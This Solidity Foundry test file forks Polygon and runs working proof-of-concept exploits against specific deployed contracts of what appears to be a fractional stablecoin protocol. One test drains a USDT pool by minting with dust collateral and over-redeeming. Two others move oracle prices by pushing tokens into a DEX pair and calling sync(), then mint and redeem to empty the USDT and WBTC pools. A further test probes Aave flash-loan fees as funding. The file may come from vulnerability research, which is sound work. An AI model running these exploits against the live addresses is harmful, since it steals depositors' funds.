// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20X { function balanceOf(address) external view returns(uint256); function totalSupply() external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface IPoolX {
    function mint(uint256 _collateral_amount, uint256 _share_amount, uint256 _dollar_out_min) external;
    function redeem(uint256 _dollar_amount, uint256 _share_out_min, uint256 _collateral_out_min) external;
    function collectRedemption() external;
    function collateral() external view returns(address);
    function dollar() external view returns(address);
    function share() external view returns(address);
    function treasury() external view returns(address);
    function oracle() external view returns(address);
    function getCollateralPrice() external view returns(uint256);
    function unclaimed_pool_collateral() external view returns(uint256);
    function redeem_collateral_balances(address) external view returns(uint256);
    function collect_redemption_delay() external view returns(uint256);
    function redemption_delay() external view returns(uint256);
    function migrated() external view returns(bool);
}
interface ITreasuryX {
    function updateOracles() external;
    function dollarPrice() external view returns(uint256);
    function sharePrice() external view returns(uint256);
    function effective_collateral_ratio() external view returns(uint256);
    function target_collateral_ratio() external view returns(uint256);
    function refreshCollateralRatio() external;
    function hasPool(address) external view returns(bool);
}
interface IPairX { function getReserves() external view returns(uint112,uint112,uint32); function sync() external; function token0() external view returns(address); function token1() external view returns(address); }
interface IAavePoolX { function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external; function FLASHLOAN_PREMIUM_TOTAL() external view returns(uint128); }
interface IATokenX { function balanceOf(address) external view returns(uint256); }

contract FreshArganoTest is Test {
    address constant USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant WBTC = 0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6;
    address constant POOL_U1 = 0xc477EB0071f9BB9cf17b6364d5d2b9EE4540e8F5;
    address constant POOL_U2 = 0x941256B916aDD1e0939C955c5c621768F83E5ed0;
    address constant TREAS_U = 0x9ad9960C788a5345ac37bE638a5593b8e00f8982;
    address constant DOLLAR_U = 0xb98084b918e0F5C769a2BfC1DC820b4515Dd696E;
    address constant PAIR_U = 0x29D2415887cc58b0FFACbD3b08f591DD294883eB;
    address constant POOL_B = 0x9341755A2DC178c1278B5cB701e8436187c1A881;
    address constant TREAS_B = 0xABF0480DF2E9876C373CD6d6C963E95447BF750C;
    address constant DOLLAR_B = 0x8082E780047C0bde420DD730AD3C0D7659a58027;
    address constant PAIR_B = 0x35195cDEf9008BaD0090886C4aFde778D1C6532e;
    address constant AAVE_POOL = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
    address constant AUSDT = 0x6ab707Aca953eDAeFBc4fD23bA73294241490620;
    address constant AWBTC = 0x078f358208685046a11C85e8ad32895DED33A249;
    address attacker = address(0xBEEF);
    uint256 constant PIN = 99629000;
    uint256 lastPremium;

    function setUp() public { vm.createSelectFork(vm.envString("POLY_RPC"), PIN); }

    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns(bool) {
        emit log_named_uint("aave premium paid", premium);
        IERC20X(asset).approve(AAVE_POOL, amount + premium);
        lastPremium = premium;
        return true;
    }

    function test_fresh_bugA() public {
        deal(USDT, attacker, 1_000_000);
        uint256 startBal = IERC20X(USDT).balanceOf(attacker);
        emit log_named_uint("pool U1 USDT before", IERC20X(USDT).balanceOf(POOL_U1));
        emit log_named_uint("D stale", ITreasuryX(TREAS_U).dollarPrice());
        vm.startPrank(attacker);
        IERC20X(USDT).approve(POOL_U1, type(uint256).max);
        ITreasuryX(TREAS_U).updateOracles();
        emit log_named_uint("D fresh", ITreasuryX(TREAS_U).dollarPrice());
        emit log_named_uint("P fresh", IPoolX(POOL_U1).getCollateralPrice());
        emit log_named_uint("e fresh", ITreasuryX(TREAS_U).effective_collateral_ratio());
        IPoolX(POOL_U1).mint(1, 0, 0);
        uint256 dMinted = IERC20X(DOLLAR_U).balanceOf(attacker);
        emit log_named_uint("dMinted", dMinted);
        uint256 D = ITreasuryX(TREAS_U).dollarPrice();
        uint256 P = IPoolX(POOL_U1).getCollateralPrice();
        uint256 e = ITreasuryX(TREAS_U).effective_collateral_ratio();
        uint256 B = IERC20X(USDT).balanceOf(POOL_U1);
        uint256 dRedeem = (B - 1000) * 1e9 * P / (996 * D * e);
        emit log_named_uint("dRedeem", dRedeem);
        IPoolX(POOL_U1).redeem(dRedeem, 0, 0);
        uint256 claim = IPoolX(POOL_U1).redeem_collateral_balances(attacker);
        emit log_named_uint("claim", claim);
        vm.roll(block.number + 2);
        IPoolX(POOL_U1).collectRedemption();
        vm.stopPrank();
        uint256 endBal = IERC20X(USDT).balanceOf(attacker);
        emit log_named_uint("attacker USDT end", endBal);
        emit log_named_uint("profit raw", endBal - startBal);
        emit log_named_uint("pool U1 USDT after", IERC20X(USDT).balanceOf(POOL_U1));
        assertGt(endBal, startBal);
    }

    function test_fresh_bugA_immediate_collect_reverts() public {
        deal(USDT, attacker, 1_000_000);
        vm.startPrank(attacker);
        IERC20X(USDT).approve(POOL_U1, type(uint256).max);
        ITreasuryX(TREAS_U).updateOracles();
        IPoolX(POOL_U1).mint(1, 0, 0);
        uint256 D = ITreasuryX(TREAS_U).dollarPrice();
        uint256 P = IPoolX(POOL_U1).getCollateralPrice();
        uint256 e = ITreasuryX(TREAS_U).effective_collateral_ratio();
        uint256 B = IERC20X(USDT).balanceOf(POOL_U1);
        uint256 dRedeem = (B - 1000) * 1e9 * P / (996 * D * e);
        IPoolX(POOL_U1).redeem(dRedeem, 0, 0);
        vm.expectRevert();
        IPoolX(POOL_U1).collectRedemption();
        vm.stopPrank();
    }

    function test_negative_normal_pool_does_not_drain() public {
        deal(USDT, attacker, 1_000_000);
        uint256 startBal = IERC20X(USDT).balanceOf(attacker);
        uint256 balBefore = IERC20X(USDT).balanceOf(POOL_U2);
        vm.startPrank(attacker);
        IERC20X(USDT).approve(POOL_U2, type(uint256).max);
        ITreasuryX(TREAS_U).updateOracles();
        IPoolX(POOL_U2).mint(1, 0, 0);
        uint256 dBal = IERC20X(DOLLAR_U).balanceOf(attacker);
        IPoolX(POOL_U2).redeem(dBal, 0, 0);
        uint256 claim = IPoolX(POOL_U2).redeem_collateral_balances(attacker);
        emit log_named_uint("dBal minted normal pool", dBal);
        emit log_named_uint("normal pool claim", claim);
        vm.roll(block.number + 2);
        if (claim > 0) IPoolX(POOL_U2).collectRedemption();
        vm.stopPrank();
        uint256 endBal = IERC20X(USDT).balanceOf(attacker);
        emit log_named_uint("normal pool attacker end", endBal);
        emit log_named_uint("normal pool bal before", balBefore);
        emit log_named_uint("normal pool bal after", IERC20X(USDT).balanceOf(POOL_U2));
        assertLt(endBal, startBal);
    }

    function test_usdt_bugB_fresh() public {
        deal(USDT, attacker, 1_000_000_000);
        uint256 startBal = IERC20X(USDT).balanceOf(attacker);
        emit log_named_uint("attacker USDT start", startBal);
        emit log_named_uint("pool USDT start", IERC20X(USDT).balanceOf(POOL_U2));
        vm.startPrank(attacker);
        IERC20X(USDT).approve(POOL_U2, type(uint256).max);
        emit log_named_uint("D stale", ITreasuryX(TREAS_U).dollarPrice());
        ITreasuryX(TREAS_U).updateOracles();
        uint256 D0 = ITreasuryX(TREAS_U).dollarPrice();
        uint256 P0 = IPoolX(POOL_U2).getCollateralPrice();
        emit log_named_uint("D baseline", D0);
        emit log_named_uint("P collateral", P0);
        (uint112 r0, uint112 r1,) = IPairX(PAIR_U).getReserves();
        emit log_named_uint("pair r0 start", r0); emit log_named_uint("pair r1 start", r1);
        uint256 targetR0 = 1e12;
        uint256 dSeed = targetR0 - uint256(r0);
        uint256 cSeed = (dSeed * D0 + (P0 * 997 * 1e9) - 1) / (P0 * 997 * 1e9);
        emit log_named_uint("cSeed calc", cSeed);
        IPoolX(POOL_U2).mint(cSeed, 0, 0);
        uint256 dSeedMinted = IERC20X(DOLLAR_U).balanceOf(attacker);
        emit log_named_uint("dSeed minted", dSeedMinted);
        IERC20X(DOLLAR_U).transfer(PAIR_U, dSeedMinted);
        IPairX(PAIR_U).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasuryX(TREAS_U).updateOracles();
        uint256 Dlow = ITreasuryX(TREAS_U).dollarPrice();
        emit log_named_uint("D low", Dlow);
        uint256 rHigh = 1000;
        uint256 DhighGuess = P0 * rHigh;
        uint256 B = IERC20X(USDT).balanceOf(POOL_U2);
        uint256 e = ITreasuryX(TREAS_U).effective_collateral_ratio();
        uint256 dNeedGuess = (B - 1000) * 1e21 * P0 / (996 * DhighGuess * e);
        uint256 dMain = dNeedGuess * 2;
        uint256 cMain = (dMain * Dlow + (P0 * 997 * 1e9) - 1) / (P0 * 997 * 1e9);
        emit log_named_uint("cMain calc", cMain);
        IPoolX(POOL_U2).mint(cMain, 0, 0);
        (r0, r1,) = IPairX(PAIR_U).getReserves();
        if (r1 < rHigh) IERC20X(USDT).transfer(PAIR_U, rHigh - uint256(r1));
        IPairX(PAIR_U).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasuryX(TREAS_U).updateOracles();
        uint256 Dhigh = ITreasuryX(TREAS_U).dollarPrice();
        emit log_named_uint("D high", Dhigh);
        uint256 B2 = IERC20X(USDT).balanceOf(POOL_U2);
        uint256 dRedeem = (B2 - 1000) * 1e21 * P0 / (996 * Dhigh * e);
        uint256 dBal = IERC20X(DOLLAR_U).balanceOf(attacker);
        if (dRedeem > dBal) dRedeem = dBal;
        IPoolX(POOL_U2).redeem(dRedeem, 0, 0);
        vm.roll(block.number + 10);
        IPoolX(POOL_U2).collectRedemption();
        vm.stopPrank();
        uint256 endBal = IERC20X(USDT).balanceOf(attacker);
        emit log_named_uint("attacker USDT end", endBal);
        emit log_named_uint("profit raw", endBal - startBal);
        emit log_named_uint("pool USDT end", IERC20X(USDT).balanceOf(POOL_U2));
        assertGt(endBal, startBal);
    }

    function test_wbtc_bugB_fresh() public {
        deal(WBTC, attacker, 10_000_000);
        uint256 startBal = IERC20X(WBTC).balanceOf(attacker);
        emit log_named_uint("attacker WBTC start sats", startBal);
        emit log_named_uint("pool WBTC start sats", IERC20X(WBTC).balanceOf(POOL_B));
        vm.startPrank(attacker);
        IERC20X(WBTC).approve(POOL_B, type(uint256).max);
        emit log_named_uint("D stale", ITreasuryX(TREAS_B).dollarPrice());
        ITreasuryX(TREAS_B).updateOracles();
        uint256 D0 = ITreasuryX(TREAS_B).dollarPrice();
        uint256 P0 = IPoolX(POOL_B).getCollateralPrice();
        emit log_named_uint("D baseline", D0);
        emit log_named_uint("P collateral", P0);
        (uint112 r0, uint112 r1,) = IPairX(PAIR_B).getReserves();
        uint256 targetR1 = uint256(r0) * 1e10;
        uint256 dSeed = targetR1 - uint256(r1);
        uint256 cSeed = (dSeed * D0 + (P0 * 997 * 1e7) - 1) / (P0 * 997 * 1e7);
        emit log_named_uint("cSeed calc sats", cSeed);
        IPoolX(POOL_B).mint(cSeed, 0, 0);
        uint256 dSeedMinted = IERC20X(DOLLAR_B).balanceOf(attacker);
        emit log_named_uint("dSeed minted", dSeedMinted);
        IERC20X(DOLLAR_B).transfer(PAIR_B, dSeedMinted);
        IPairX(PAIR_B).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasuryX(TREAS_B).updateOracles();
        uint256 Dlow = ITreasuryX(TREAS_B).dollarPrice();
        emit log_named_uint("D low", Dlow);
        uint256 rHigh = 10;
        uint256 DhighGuess = P0 * rHigh;
        uint256 B = IERC20X(WBTC).balanceOf(POOL_B);
        uint256 e = ITreasuryX(TREAS_B).effective_collateral_ratio();
        uint256 dNeedGuess = (B - 1) * 1e19 * P0 / (996 * DhighGuess * e);
        uint256 dMain = dNeedGuess * 2;
        uint256 cMain = (dMain * Dlow + (P0 * 997 * 1e7) - 1) / (P0 * 997 * 1e7);
        emit log_named_uint("cMain calc sats", cMain);
        IPoolX(POOL_B).mint(cMain, 0, 0);
        (r0, r1,) = IPairX(PAIR_B).getReserves();
        if (r0 < rHigh) IERC20X(WBTC).transfer(PAIR_B, rHigh - uint256(r0));
        IPairX(PAIR_B).sync();
        vm.warp(block.timestamp + 601); vm.roll(block.number + 300);
        ITreasuryX(TREAS_B).updateOracles();
        uint256 Dhigh = ITreasuryX(TREAS_B).dollarPrice();
        emit log_named_uint("D high", Dhigh);
        uint256 B2 = IERC20X(WBTC).balanceOf(POOL_B);
        uint256 dRedeem = (B2 - 1) * 1e19 * P0 / (996 * Dhigh * e);
        uint256 dBal = IERC20X(DOLLAR_B).balanceOf(attacker);
        if (dRedeem > dBal) dRedeem = dBal;
        IPoolX(POOL_B).redeem(dRedeem, 0, 0);
        vm.roll(block.number + 10);
        IPoolX(POOL_B).collectRedemption();
        vm.stopPrank();
        uint256 endBal = IERC20X(WBTC).balanceOf(attacker);
        emit log_named_uint("attacker WBTC end sats", endBal);
        emit log_named_uint("profit sats", endBal - startBal);
        emit log_named_uint("pool WBTC end sats", IERC20X(WBTC).balanceOf(POOL_B));
        assertGt(endBal, startBal);
    }

    function test_flashloan_aave_wbtc_and_usdt() public {
        emit log_named_uint("aave premium bps", IAavePoolX(AAVE_POOL).FLASHLOAN_PREMIUM_TOTAL());
        emit log_named_uint("aUSDT available", IERC20X(USDT).balanceOf(AUSDT));
        emit log_named_uint("aWBTC available", IERC20X(WBTC).balanceOf(AWBTC));
        deal(USDT, address(this), 1000);
        deal(WBTC, address(this), 1000);
        IAavePoolX(AAVE_POOL).flashLoanSimple(address(this), WBTC, 247, "", 0);
        emit log_named_uint("WBTC premium paid for 247 sats", lastPremium);
        IAavePoolX(AAVE_POOL).flashLoanSimple(address(this), USDT, 1, "", 0);
        emit log_named_uint("USDT premium paid for 1 raw", lastPremium);
        assertGt(lastPremium, 0);
    }
}
